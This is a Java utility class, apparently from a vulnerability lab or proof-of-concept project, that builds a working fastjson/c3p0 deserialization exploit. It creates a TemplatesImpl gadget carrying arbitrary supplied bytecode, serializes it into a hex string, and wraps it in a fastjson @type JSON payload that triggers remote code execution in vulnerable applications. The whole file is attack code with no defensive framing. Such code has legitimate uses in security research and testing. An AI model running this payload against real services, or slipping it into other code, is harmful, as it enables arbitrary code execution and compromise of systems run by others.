package com.vuln.util;

import com.alibaba.fastjson.JSONArray;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;

public final class C3p0PayloadBuilder {
    private C3p0PayloadBuilder() {
    }

    public static String buildHexAsciiSerializedMap(byte[] templatesBytes) throws Exception {
        Object templates = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl").newInstance();
        setField(templates, "_bytecodes", new byte[][]{templatesBytes});
        setField(templates, "_name", "c3p0-proof");
        setField(templates, "_tfactory", null);

        JSONArray array = new JSONArray();
        array.add(templates);

        BadAttributeValueExpException bad = new BadAttributeValueExpException(null);
        setField(bad, "val", array);

        HashMap<Object, Object> map = new HashMap<>();
        map.put(templates, bad);
        return bytesToHex(serialize(map));
    }

    public static String buildFastjsonPayload(String hex) {
        return "{\n"
            + "  \"a\": {\n"
            + "    \"@type\": \"java.lang.Class\",\n"
            + "    \"val\": \"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\"\n"
            + "  },\n"
            + "  \"b\": {\n"
            + "    \"@type\": \"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\",\n"
            + "    \"userOverridesAsString\": \"HexAsciiSerializedMap:" + hex + ";\"\n"
            + "  }\n"
            + "}";
    }

    private static byte[] serialize(Object value) throws Exception {
        ByteArrayOutputStream raw = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(raw)) {
            out.writeObject(value);
        }
        return raw.toByteArray();
    }

    private static void setField(Object target, String name, Object value) throws Exception {
        Field field = target.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(target, value);
    }

    private static String bytesToHex(byte[] bytes) {
        StringBuilder hex = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) {
            String item = Integer.toHexString(b & 0xff);
            if (item.length() == 1) {
                hex.append('0');
            }
            hex.append(item);
        }
        return hex.toString();
    }
}
